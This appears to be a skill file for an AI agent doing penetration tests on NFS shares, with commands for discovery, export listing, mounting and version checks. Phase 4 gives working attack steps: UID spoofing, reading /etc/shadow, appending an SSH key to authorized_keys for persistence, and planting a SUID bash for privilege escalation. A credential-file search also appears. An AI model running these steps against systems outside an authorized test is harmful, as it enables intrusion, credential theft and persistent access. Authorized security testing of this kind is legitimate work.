---
name: nfs-share-enumeration
description: >
  showmount -e for export listing, NFS mount and access, UID/GID spoofing for
  access bypass, nfs-ls/nfs-statfs nmap scripts, identifying world-readable shares,
  NFSv3 vs NFSv4 differences. Use when enumerating NFS exports or testing NFS
  share permissions.
---

# NFS Share Enumeration

## Purpose

Enumerate Network File System (NFS) exports to discover shared directories,
analyze access controls, test UID/GID-based permission bypass, and access
sensitive file contents. NFS is commonly used in Unix/Linux environments for
file sharing, and misconfigurations frequently allow unauthorized access through
weak export rules, world-readable shares, and exploitable UID/GID trust models.
NFS enumeration is essential for identifying lateral movement and privilege
escalation paths in internal network assessments.

## Prerequisites

- Network access to target NFS ports (TCP/UDP 2049 for NFS, TCP/UDP 111 for
  RPCBind/Portmapper)
- Tools installed: showmount, mount.nfs, nmap, rpcinfo, nfsstat,
  nfs-common package (Debian/Ubuntu), metasploit framework
- Root/sudo access on the testing machine for mounting NFS shares
- Understanding of NFS versions (NFSv2, NFSv3, NFSv4) and their security models
- Knowledge of UID/GID permission model in Unix systems
- Ability to create local user accounts with specific UID/GID values

## Core Workflow

### Phase 1: NFS Service Discovery

Identify hosts running NFS services and related RPC services.

1. Scan for NFS and RPCBind services:
   ```
   nmap -p 111,2049 --open -sV -oA nfs-discovery <target-range>
   ```

2. Enumerate RPC services to identify NFS:
   ```
   rpcinfo -p <target>
   ```

3. Nmap RPC enumeration for NFS-related services:
   ```
   nmap -p 111 --script rpcinfo -oN rpc-info.txt <target>
   ```

4. Check NFS version support:
   ```
   rpcinfo -s <target> | grep nfs
   ```

5. Nmap NFS service detection with version:
   ```
   nmap -p 2049 -sV --script nfs-showmount,nfs-statfs,nfs-ls <target>
   ```

6. Scan for all RPC ports (NFS may use dynamic high ports in NFSv3):
   ```
   nmap -p 111 --script rpcinfo -oN rpcinfo-full.txt <target>
   ```

### Phase 2: Export Enumeration

List all NFS exports and their access restrictions.

1. List NFS exports with showmount:
   ```
   showmount -e <target>
   ```

2. List all mount points:
   ```
   showmount -a <target>
   ```

3. List connected clients:
   ```
   showmount -d <target>
   ```

4. Nmap NFS showmount script:
   ```
   nmap -p 2049 --script nfs-showmount -oN nfs-exports.txt <target>
   ```

5. Metasploit NFS export scanner:
   ```
   msfconsole -q -x "use auxiliary/scanner/nfs/nfsmount; \
     set RHOSTS <target>; run; exit"
   ```

6. Analyze export restrictions:
   - `*` or no restriction: World-accessible (critical finding)
   - Specific subnet (e.g., 10.0.0.0/24): Subnet-restricted
   - Specific host: Host-restricted
   - `root_squash`: Root mapped to nobody (default)
   - `no_root_squash`: Root retains privileges (dangerous)
   - `all_squash`: All users mapped to nobody

### Phase 3: Mount and Access Testing

Mount discovered exports and test file access.

1. Create a local mount point:
   ```
   mkdir -p /tmp/nfs-mount
   ```

2. Mount an NFS export (NFSv3):
   ```
   mount -t nfs -o vers=3 <target>:<export-path> /tmp/nfs-mount
   ```

3. Mount an NFS export (NFSv4):
   ```
   mount -t nfs4 <target>:<export-path> /tmp/nfs-mount
   ```

4. Mount with nolock option (if lock daemon issues):
   ```
   mount -t nfs -o vers=3,nolock <target>:<export-path> /tmp/nfs-mount
   ```

5. List mounted share contents:
   ```
   ls -la /tmp/nfs-mount/
   ```

6. Check file ownership (UID/GID values):
   ```
   ls -lan /tmp/nfs-mount/
   ```

7. Search for sensitive files:
   ```
   find /tmp/nfs-mount -name "*.conf" -o -name "*.cfg" -o -name "*.ini" \
     -o -name "*.bak" -o -name "*.sql" -o -name "*.key" -o -name "*.pem" \
     -o -name "id_rsa" -o -name "authorized_keys" -o -name ".bash_history" \
     -o -name "shadow" -o -name "passwd" 2>/dev/null
   ```

8. Nmap NFS file listing without mounting:
   ```
   nmap -p 2049 --script nfs-ls -oN nfs-ls.txt <target>
   ```

9. Nmap NFS filesystem statistics:
   ```
   nmap -p 2049 --script nfs-statfs -oN nfs-statfs.txt <target>
   ```

### Phase 4: UID/GID Spoofing for Access Bypass

Exploit NFS UID/GID trust model to access restricted files.

1. Identify file ownership on the mounted share:
   ```
   ls -lan /tmp/nfs-mount/
   ```

2. Create a local user matching the target UID:
   ```
   useradd -u <target-uid> nfs-spoof-user
   su - nfs-spoof-user
   ```

3. Access files as the spoofed user:
   ```
   cat /tmp/nfs-mount/<restricted-file>
   ```

4. Test write access with spoofed UID:
   ```
   touch /tmp/nfs-mount/test-write-access
   ```

5. Test root access if no_root_squash is set:
   ```
   # As root on the attacking machine
   cat /tmp/nfs-mount/etc/shadow
   ```

6. Plant SSH key for persistence (if authorized):
   ```
   # If .ssh directory is accessible and writable
   cp /tmp/nfs-mount/home/<user>/.ssh/authorized_keys /tmp/backup-keys
   echo "<your-ssh-public-key>" >> /tmp/nfs-mount/home/<user>/.ssh/authorized_keys
   ```

7. Create SUID binary for privilege escalation (if no_root_squash):
   ```
   # As root on attacker machine
   cp /bin/bash /tmp/nfs-mount/tmp/suid-bash
   chmod +s /tmp/nfs-mount/tmp/suid-bash
   ```
   Note: Only perform SUID binary creation if explicitly authorized.

8. NFSv4 with Kerberos may require different approach:
   ```
   mount -t nfs4 -o sec=krb5 <target>:<export-path> /tmp/nfs-mount
   ```

### Phase 5: NFSv3 vs NFSv4 Enumeration Differences

Understand and exploit version-specific behaviors.

1. Determine supported NFS versions:
   ```
   rpcinfo -p <target> | grep nfs
   ```

2. NFSv3 characteristics to check:
   - Uses auxiliary protocols (mountd, lockd, statd) on dynamic ports
   - AUTH_SYS authentication (UID/GID based, easily spoofable)
   - IP-based export restrictions only
   - No built-in encryption

3. NFSv4 characteristics to check:
   - Single port (2049), no auxiliary protocols
   - Supports Kerberos authentication (sec=krb5, krb5i, krb5p)
   - ACL support beyond traditional Unix permissions
   - Pseudo-filesystem (single root mount point)
   - ID mapping (names instead of numeric UID/GID)

4. Test NFSv4 ACL retrieval:
   ```
   nfs4_getfacl /tmp/nfs-mount/<file>
   ```

5. Test NFSv4 ID mapping:
   ```
   mount -t nfs4 <target>:/ /tmp/nfs-mount
   ls -la /tmp/nfs-mount/
   ```

6. Force specific NFS version for testing:
   ```
   mount -t nfs -o vers=3 <target>:<export> /tmp/nfs-v3
   mount -t nfs -o vers=4.0 <target>:<export> /tmp/nfs-v4
   mount -t nfs -o vers=4.1 <target>:<export> /tmp/nfs-v41
   ```

### Phase 6: Comprehensive NFS Security Assessment

Perform a complete security evaluation of NFS configurations.

1. Check for world-readable exports (accessible by anyone):
   ```
   showmount -e <target> | grep "*"
   ```

2. Verify root_squash enforcement:
   ```
   # Mount the share as root and attempt to create a root-owned file
   touch /tmp/nfs-mount/root-test-file
   ls -la /tmp/nfs-mount/root-test-file
   # If owner is nobody/nfsnobody, root_squash is active
   # If owner is root, no_root_squash is configured (vulnerability)
   ```

3. Check for all_squash enforcement:
   ```
   # Mount and check if all files appear as nobody
   ls -lan /tmp/nfs-mount/
   ```

4. Enumerate NFS-related ports for firewall bypass:
   ```
   rpcinfo -p <target> | grep -E "mountd|nfs|nlockmgr|status"
   ```

5. Clean up after testing:
   ```
   rm -f /tmp/nfs-mount/test-write-access
   rm -f /tmp/nfs-mount/root-test-file
   umount /tmp/nfs-mount
   rmdir /tmp/nfs-mount
   userdel nfs-spoof-user 2>/dev/null
   ```

## Quick Reference

| Task                          | Command                                               |
|-------------------------------|-------------------------------------------------------|
| List NFS exports              | `showmount -e <target>`                               |
| List connected clients        | `showmount -a <target>`                               |
| Mount NFSv3 share             | `mount -t nfs -o vers=3 <target>:/share /mnt`         |
| Mount NFSv4 share             | `mount -t nfs4 <target>:/share /mnt`                  |
| RPC service listing           | `rpcinfo -p <target>`                                 |
| Nmap NFS scripts              | `nmap -p2049 --script nfs-* <target>`                 |
| File listing without mount    | `nmap -p2049 --script nfs-ls <target>`                |
| Filesystem stats              | `nmap -p2049 --script nfs-statfs <target>`            |
| NFSv4 ACL check               | `nfs4_getfacl /mnt/file`                              |
| MSF NFS scanner               | `auxiliary/scanner/nfs/nfsmount`                      |

## Constraints

- Always operate within the authorized scope of engagement.
- Mounting NFS shares requires root/sudo privileges on the testing machine.
- UID/GID spoofing creates local user accounts; clean them up after testing.
- SUID binary creation on NFS shares is a high-impact action; obtain explicit
  authorization before performing this step.
- Large NFS shares may take significant time to enumerate; use targeted searches.
- NFSv4 with Kerberos authentication is significantly harder to exploit than
  NFSv3 with AUTH_SYS.
- Always unmount shares and remove test files when enumeration is complete.
- NFS traffic is unencrypted by default (except NFSv4 with krb5p); be aware
  of network sniffing risks.
- Some NFS exports may have subtree_check enabled, which can cause access issues.
- Document all accessible exports, files discovered, and permission bypass
  methods for the engagement report.
